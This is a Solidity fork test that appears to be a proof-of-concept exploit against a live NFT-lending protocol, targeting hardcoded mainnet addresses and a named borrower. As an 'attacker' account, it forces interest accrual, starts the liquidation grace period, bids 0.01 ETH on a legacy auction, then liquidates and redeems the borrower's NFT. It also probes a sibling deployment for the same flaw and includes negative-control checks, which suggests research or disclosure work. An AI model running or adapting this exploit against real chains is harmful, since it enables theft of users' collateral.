// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function roll(uint256) external;
    function deal(address, uint256) external;
    function prank(address) external;
    function envString(string calldata) external returns (string memory);
    function envUint(string calldata) external returns (uint256);
}

interface IMToken {
    function accrueInterest(uint240 mToken) external returns (uint);
    function thisFungibleMToken() external view returns (uint240);
    function borrowBalanceStored(address account, uint240 mToken) external view returns (uint);
    function accrualBlockNumber(uint240 mToken) external view returns (uint256);
    function borrowIndex(uint240 mToken) external view returns (uint256);
    function borrowRatePerBlock(uint240 mToken) external view returns (uint256);
    function totalBorrows(uint240 mToken) external view returns (uint256);
    function getCash(uint240 mToken) external view returns (uint256);
}
interface IMtroller {
    function getAccountLiquidity(address account) external view returns (uint, uint, uint);
    function liquidateERC721Allowed(uint240 mToken) external returns (uint);
    function collateralFactorMantissa(uint240 mToken) external view returns (uint);
    function getPrice(uint240 mToken) external view returns (uint);
}
interface IMERC721 {
    function ownerOf(uint256 tokenId) external view returns (address);
    function underlyingIDs(uint240 mToken) external view returns (uint256);
    function startGracePeriod(uint240 mToken) external returns (uint);
    function addAuctionBid(uint240 mToken) external payable;
    function liquidateToPaymentToken(uint240 mToken) external returns (uint);
    function lastBlockGracePeriod(uint240 mToken) external view returns (uint);
    function redeem(uint240 mToken) external returns (uint);
}
interface IOldAuction {
    function addOfferETH(uint240 mToken) external payable;
    function getMaxOffer(uint240 mToken) external view returns (uint256);
    function getMaxOfferor(uint240 mToken) external view returns (address);
    function getCurrentOfferCount(uint240 mToken) external view returns (uint256);
}
interface IERC721View {
    function ownerOf(uint256 tokenId) external view returns (address);
}

contract Ex78ForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant MTROLLER = 0xB960a46A104bA43d20007a2A63C327F58AFbCa40;
    address constant METHER   = 0xDdf26F3529CA4dC30f484b4F9d3A7ce0b7BD1562;
    address constant MNFT     = 0x628edd22D7064f8983674cc10b667288E4a3C968;
    address constant AUCTION  = 0xEAAd05Ad0D315f4c9D01D523Ded8bc5a84117396;
    address constant GLASSES  = 0xe1A6c315Ea52cC5A80AC312096fEAf490E80a410;
    address constant BORROWER = 0x8d481496C355f5D4318618A8365aB1D51D440a2C;
    address constant ATTACKER = address(0xA11CE);
    address constant OTHER    = address(0xB0B);
    uint240 constant MTOKEN_NFT = 0x2000000000000000003628EDd22D7064F8983674cc10b667288e4a3c968;
    uint240 constant MTOKEN_0   = 0x2000000000000000001628EDd22D7064F8983674cc10b667288e4a3c968;
    uint240 constant MTOKEN_1   = 0x2000000000000000002628EDd22D7064F8983674cc10b667288e4a3c968;
    uint240 constant ETH_ID = 0x1000000000000000001ddf26f3529ca4dc30f484b4f9d3a7ce0b7bd1562;

    // Sandbox live sibling constants (same stale accrual pattern)
    address constant SAND_METHER = 0xa4879aC3124436d2FCFe85aB98ad3f4499059631;
    address constant SAND_MTROLLER = 0xedf0b3E8324fF917AaFb6eeF2D6f1c130B420F4C;
    uint240 constant SAND_ETH_ID = 0x1000000000000000001a4879ac3124436d2fcfe85ab98ad3f4499059631;
    uint240 constant SAND_MTOKEN = 0x20000000000000000010179dA4b34c1139B82Fe55b2f5b66763d5722a5e;

    bytes32 constant MTROLLER_CODEHASH = 0x726e258e42bd1c71e31cd392bf433f631706cbab37b50dd24846d8923a5b4ab5;
    bytes32 constant METHER_CODEHASH   = 0x562d7d5882bacd83a927bf6dd025df9c9e15271f716902c4ed56ce828424b896;
    bytes32 constant MNFT_CODEHASH     = 0x46ce55959f3f4efafaffa1520db0cf571e3e3bd97bf9b873b6bbe69b1dc9a526;
    bytes32 constant AUCTION_CODEHASH  = 0x69bd2e36eb56c1c22f1db28fb4a534c1f67430517e8eae886e7ea18f358de424;
    bytes32 constant GLASSES_CODEHASH  = 0x28cd42e2dc53aee6399e436c925df240998ffa5fd3b011498d8ee7c7a7c3dcba;

    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);
    event log_named_address(string key, address val);
    event log_named_bool(string key, bool val);

    function _fork(uint256 blockNo) internal returns (string memory url) {
        url = vm.envString("FORK_RPC_URL");
        vm.createSelectFork(url, blockNo);
    }

    function test_live_state_and_glasses_exploit() public {
        uint256 liveBlock = vm.envUint("LIVE_BLOCK");
        _fork(liveBlock);
        require(keccak256(MTROLLER.code) == MTROLLER_CODEHASH, "mtroller codehash changed");
        require(keccak256(METHER.code) == METHER_CODEHASH, "mEther codehash changed");
        require(keccak256(MNFT.code) == MNFT_CODEHASH, "mNFT codehash changed");
        require(keccak256(AUCTION.code) == AUCTION_CODEHASH, "auction codehash changed");
        require(keccak256(GLASSES.code) == GLASSES_CODEHASH, "NFT codehash changed");

        uint240 ethId = IMToken(METHER).thisFungibleMToken();
        require(ethId == ETH_ID, "ethId changed");
        uint debtBefore = IMToken(METHER).borrowBalanceStored(BORROWER, ethId);
        (uint err0, uint liq0, uint short0) = IMtroller(MTROLLER).getAccountLiquidity(BORROWER);
        uint allowedBefore = IMtroller(MTROLLER).liquidateERC721Allowed(MTOKEN_NFT);
        uint price = IMtroller(MTROLLER).getPrice(MTOKEN_NFT);
        uint cf = IMtroller(MTROLLER).collateralFactorMantissa(MTOKEN_NFT);
        uint graceBefore = IMERC721(MNFT).lastBlockGracePeriod(MTOKEN_NFT);
        uint offersBefore = IOldAuction(AUCTION).getCurrentOfferCount(MTOKEN_NFT);
        uint maxOfferBefore = IOldAuction(AUCTION).getMaxOffer(MTOKEN_NFT);
        uint accrueBlock = IMToken(METHER).accrualBlockNumber(ethId);
        uint rate = IMToken(METHER).borrowRatePerBlock(ethId);
        uint index = IMToken(METHER).borrowIndex(ethId);
        address nftOwnerBefore = IMERC721(MNFT).ownerOf(uint256(MTOKEN_NFT));

        emit log_named_uint("live_block", liveBlock);
        emit log_named_uint("live_timestamp", block.timestamp);
        emit log_named_uint("mether_accrualBlock", accrueBlock);
        emit log_named_uint("mether_borrowRatePerBlock", rate);
        emit log_named_uint("mether_borrowIndex", index);
        emit log_named_uint("debt_before", debtBefore);
        emit log_named_uint("liq_err_before", err0);
        emit log_named_uint("liq_eth_before", liq0);
        emit log_named_uint("short_before", short0);
        emit log_named_uint("liqAllowed_before", allowedBefore);
        emit log_named_uint("price", price);
        emit log_named_uint("cf", cf);
        emit log_named_uint("grace_before", graceBefore);
        emit log_named_uint("offers_before", offersBefore);
        emit log_named_uint("maxOffer_before", maxOfferBefore);
        emit log_named_address("mNFT_owner_before", nftOwnerBefore);
        emit log_named_address("nft4_owner_before", IERC721View(GLASSES).ownerOf(4));
        emit log_named_uint("auction_eth_balance", AUCTION.balance);
        require(allowedBefore == 3, "unexpectedly liquidatable before accrual");
        require(graceBefore == 0 && offersBefore == 0 && maxOfferBefore == 0, "auction state changed");
        require(nftOwnerBefore == BORROWER, "mNFT owner changed");

        // Negative control 1: liquidation before interest accrual must fail / not transfer NFT.
        vm.prank(ATTACKER);
        (bool ok1, uint e1) = _tryLiquidate();
        emit log_named_bool("neg_before_accrue_liquidate_success", ok1 && e1 == 0);
        require(!(ok1 && e1 == 0), "liquidated before accrual");
        require(IERC721View(GLASSES).ownerOf(4) == MNFT, "NFT moved before accrual");

        // Permissionless accrueInterest called by unprivileged attacker.
        vm.prank(ATTACKER);
        uint aerr = IMToken(METHER).accrueInterest(ethId);
        emit log_named_uint("accrue_err", aerr);
        require(aerr == 0, "accrueInterest failed");
        (uint err1, uint liq1, uint short1) = IMtroller(MTROLLER).getAccountLiquidity(BORROWER);
        uint allowedAfter = IMtroller(MTROLLER).liquidateERC721Allowed(MTOKEN_NFT);
        uint debtAfter = IMToken(METHER).borrowBalanceStored(BORROWER, ethId);
        emit log_named_uint("liq_err_after", err1);
        emit log_named_uint("liq_eth_after", liq1);
        emit log_named_uint("short_after", short1);
        emit log_named_uint("debt_after", debtAfter);
        emit log_named_uint("liqAllowed_after", allowedAfter);
        require(short1 > 0 && allowedAfter == 0, "not liquidatable after accrual");

        // Negative control 2: after accrual but BEFORE grace period start, liquidation must fail.
        vm.prank(ATTACKER);
        (bool ok2, uint e2) = _tryLiquidate();
        emit log_named_bool("neg_before_grace_liquidate_success", ok2 && e2 == 0);
        require(!(ok2 && e2 == 0), "liquidated before grace start");

        // Permissionless grace start; first caller becomes preferred liquidator.
        vm.prank(ATTACKER);
        uint gerr = IMERC721(MNFT).startGracePeriod(MTOKEN_NFT);
        uint graceEnd = IMERC721(MNFT).lastBlockGracePeriod(MTOKEN_NFT);
        emit log_named_uint("grace_err", gerr);
        emit log_named_uint("grace_end", graceEnd);
        emit log_named_uint("grace_length", graceEnd - block.number);
        require(gerr == 0, "grace start failed");
        require(graceEnd == block.number + 10000, "unexpected grace period");

        // Legacy TokenAuction public offer: only bid required = 0.01 ETH.
        vm.deal(ATTACKER, 1 ether);
        uint beforeBal = ATTACKER.balance;
        vm.prank(ATTACKER);
        IOldAuction(AUCTION).addOfferETH{value: 0.01 ether}(MTOKEN_NFT);
        uint maxOffer = IOldAuction(AUCTION).getMaxOffer(MTOKEN_NFT);
        uint offerCount = IOldAuction(AUCTION).getCurrentOfferCount(MTOKEN_NFT);
        emit log_named_uint("max_offer", maxOffer);
        emit log_named_uint("offer_count", offerCount);
        require(maxOffer == 0.01 ether && offerCount == 1, "offer not recorded");

        // Negative control 3: before grace expiry, liquidation must fail even with bid.
        vm.prank(ATTACKER);
        (bool ok3, uint e3) = _tryLiquidate();
        emit log_named_bool("neg_before_grace_end_liquidate_success", ok3 && e3 == 0);
        require(!(ok3 && e3 == 0), "liquidated before grace expiry");

        // Warp blocks past grace period, liquidate, redeem underlying NFT.
        vm.roll(graceEnd + 1);
        vm.prank(ATTACKER);
        uint lerr = IMERC721(MNFT).liquidateToPaymentToken(MTOKEN_NFT);
        emit log_named_uint("liquidate_err", lerr);
        bool mtokenOwnerIsAttacker = IMERC721(MNFT).ownerOf(uint256(MTOKEN_NFT)) == ATTACKER;
        emit log_named_bool("mtoken_owner_is_attacker", mtokenOwnerIsAttacker);
        require(lerr == 0 && mtokenOwnerIsAttacker, "liquidation failed");
        uint spent = beforeBal - ATTACKER.balance;
        emit log_named_uint("attacker_spent_wei", spent);
        require(spent == 0.01 ether, "unexpected spend");

        vm.prank(ATTACKER);
        uint rerr = IMERC721(MNFT).redeem(MTOKEN_NFT);
        emit log_named_uint("redeem_err", rerr);
        address newOwner = IERC721View(GLASSES).ownerOf(4);
        emit log_named_address("nft4_owner_after", newOwner);
        emit log_named_bool("nft4_owner_is_attacker", newOwner == ATTACKER);
        require(rerr == 0 && newOwner == ATTACKER, "redeem failed");
        emit log_named_uint("debt_still_outstanding", IMToken(METHER).borrowBalanceStored(BORROWER, ethId));
        emit log_named_uint("dead_mNFT_balance", 0);
    }

    function _tryLiquidate() internal returns (bool ok, uint errCode) {
        try IMERC721(MNFT).liquidateToPaymentToken(MTOKEN_NFT) returns (uint e) {
            return (true, e);
        } catch {
            return (false, type(uint).max);
        }
    }

    function test_negative_without_bid() public {
        uint256 liveBlock = vm.envUint("LIVE_BLOCK");
        _fork(liveBlock);
        uint240 ethId = IMToken(METHER).thisFungibleMToken();
        vm.prank(ATTACKER);
        require(IMToken(METHER).accrueInterest(ethId) == 0, "accrue failed");
        vm.prank(ATTACKER);
        require(IMERC721(MNFT).startGracePeriod(MTOKEN_NFT) == 0, "grace failed");
        uint graceEnd = IMERC721(MNFT).lastBlockGracePeriod(MTOKEN_NFT);
        vm.roll(graceEnd + 1);
        vm.prank(ATTACKER);
        (bool ok, uint e) = _tryLiquidate();
        emit log_named_uint("no_bid_liquidate_return", e);
        emit log_named_bool("no_bid_liquidate_success", ok && e == 0);
        require(!(ok && e == 0), "liquidated without a valid bid");
        require(IERC721View(GLASSES).ownerOf(4) == MNFT, "NFT moved without bid");
    }

    function test_glasses_other_borrowers_and_sandbox_sibling() public {
        uint256 liveBlock = vm.envUint("LIVE_BLOCK");
        _fork(liveBlock);
        uint240 ethId = IMToken(METHER).thisFungibleMToken();
        vm.prank(ATTACKER);
        require(IMToken(METHER).accrueInterest(ethId) == 0, "glasses accrue failed");
        emit log_named_uint("glasses_token0_allowed_after_accrue", IMtroller(MTROLLER).liquidateERC721Allowed(MTOKEN_0));
        emit log_named_uint("glasses_token1_allowed_after_accrue", IMtroller(MTROLLER).liquidateERC721Allowed(MTOKEN_1));
        emit log_named_uint("glasses_token3_allowed_after_accrue", IMtroller(MTROLLER).liquidateERC721Allowed(MTOKEN_NFT));
        require(IMtroller(MTROLLER).liquidateERC721Allowed(MTOKEN_0) == 3, "glasses token0 unexpectedly liquidatable");
        require(IMtroller(MTROLLER).liquidateERC721Allowed(MTOKEN_1) == 3, "glasses token1 unexpectedly liquidatable");

        // Sandbox sibling has stale accrual too; measure actual post-accrual state.
        address sandOwner = IMERC721(0x0179DA4b34c1139b82Fe55B2F5b66763d5722a5e).ownerOf(uint256(SAND_MTOKEN));
        uint sDebtBefore = IMToken(SAND_METHER).borrowBalanceStored(sandOwner, SAND_ETH_ID);
        emit log_named_uint("sandbox_accrual_block_before", IMToken(SAND_METHER).accrualBlockNumber(SAND_ETH_ID));
        emit log_named_uint("sandbox_rate", IMToken(SAND_METHER).borrowRatePerBlock(SAND_ETH_ID));
        emit log_named_uint("sandbox_index_before", IMToken(SAND_METHER).borrowIndex(SAND_ETH_ID));
        emit log_named_uint("sandbox_debt_before", sDebtBefore);
        vm.prank(ATTACKER);
        uint sErr = IMToken(SAND_METHER).accrueInterest(SAND_ETH_ID);
        emit log_named_uint("sandbox_accrue_err", sErr);
        emit log_named_uint("sandbox_accrual_block_after", IMToken(SAND_METHER).accrualBlockNumber(SAND_ETH_ID));
        emit log_named_uint("sandbox_index_after", IMToken(SAND_METHER).borrowIndex(SAND_ETH_ID));
        emit log_named_uint("sandbox_debt_after", IMToken(SAND_METHER).borrowBalanceStored(sandOwner, SAND_ETH_ID));
        emit log_named_uint("sandbox_allowed_after_accrue", IMtroller(SAND_MTROLLER).liquidateERC721Allowed(SAND_MTOKEN));
        emit log_named_address("sandbox_mtoken_owner", sandOwner);
        (uint se, uint sl, uint ss) = IMtroller(SAND_MTROLLER).getAccountLiquidity(sandOwner);
        emit log_named_uint("sandbox_liq_err", se);
        emit log_named_uint("sandbox_liq_eth", sl);
        emit log_named_uint("sandbox_shortfall", ss);
        require(sErr == 0, "sandbox accrue failed");
    }
}
